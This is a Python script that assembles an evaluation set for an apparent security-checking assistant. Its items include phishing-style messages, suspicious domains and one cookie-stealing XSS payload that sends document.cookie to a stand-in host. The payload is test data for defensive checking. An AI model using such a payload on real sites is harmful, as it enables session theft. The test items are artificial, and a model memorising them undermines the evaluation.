"""Hand-written evaluation set for v7: the 63 original + 32 v6 items, each with the Task line and adapter the app would use,
plus n7-* items for the v7 changes (chat box hands content to the checker, domain lookup). Ids are unchanged so results stay comparable.
Routing: verdict items go to the verdict adapter (as a scanner would send them); text items that explain a record go to explain;
everything a person types (plans, refusals, small talk) goes to act with Task: chat."""
import json, os
DEF = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(DEF, "data", "train_v7", "novel.jsonl")
DEV = {"linux": "Device: Ubuntu 22.04 (linux)", "windows": "Device: Windows 11 23H2 (windows)", "macos": "Device: macOS 14.7 (macos)",
       "android": "Device: Android 14 (android)", "ios": "Device: iOS 17.7 (ios)"}


def route(it):
    if it["kind"] == "verdict":
        return "verdict", "verdict"
    if it["kind"] == "text" and not it.get("plain"):
        return "explain", "explain"
    return "act", "chat"


items = [json.loads(l) for l in open(os.path.join(DEF, "data", "train_v6", "novel.jsonl"))]
new = [
    {"kind": "plan", "os": "android", "user": f"{DEV['android']}\nmy aunt forwarded me this, is it dodgy? amaz0n-giftcard-winners.shop/claim", "expect_type": ["plan"],
     "ok_first": ["check_text", "enrich_domain"], "readonly": True, "must_not": [], "must_include": []},
    {"kind": "plan", "os": "windows", "user": f"{DEV['windows']}\na user pasted this into our contact form, should I be worried? <script>fetch('//x.test/'+document.cookie)</script>",
     "expect_type": ["plan"], "ok_first": ["check_text"], "readonly": True, "must_not": [], "must_include": []},
    {"kind": "plan", "os": "ios", "user": f"{DEV['ios']}\ntext from 'the bank': your card is frozen, verify at secure-cardcheck.help within 2 hours. real?",
     "expect_type": ["plan"], "ok_first": ["check_text", "enrich_domain"], "readonly": True, "must_not": [], "must_include": []},
    {"kind": "plan", "os": "linux", "user": f"{DEV['linux']}\nwhen was static-assets-cache.info registered and by whom?", "expect_type": ["plan"],
     "ok_first": ["enrich_domain"], "readonly": True, "must_not": [], "must_include": ["enrich_domain"]},
    {"kind": "plan", "os": "macos", "user": f"{DEV['macos']}\nour DNS logs show lots of lookups for api-telemetry-hub.xyz. anything known about that domain?", "expect_type": ["plan"],
     "ok_first": ["enrich_domain", "query_events"], "readonly": True, "must_not": [], "must_include": ["enrich_domain"]},
    {"kind": "text", "os": "linux", "user": f"{DEV['linux']}\nwhat does a licence for your app cost?", "must_contain": [], "plain": True},
]
for i, it in enumerate(new):
    it["id"] = f"n7-{i:03d}"
out = []
for it in items + new:
    it = dict(it)
    ad, tag = route(it)
    it["adapter"], it["user"] = ad, f"Task: {tag}\n" + it["user"]
    out.append(it)
with open(OUT, "w") as f:
    for it in out:
        f.write(json.dumps(it, ensure_ascii=False) + "\n")
print(len(items), "existing +", len(new), "new items ->", OUT)
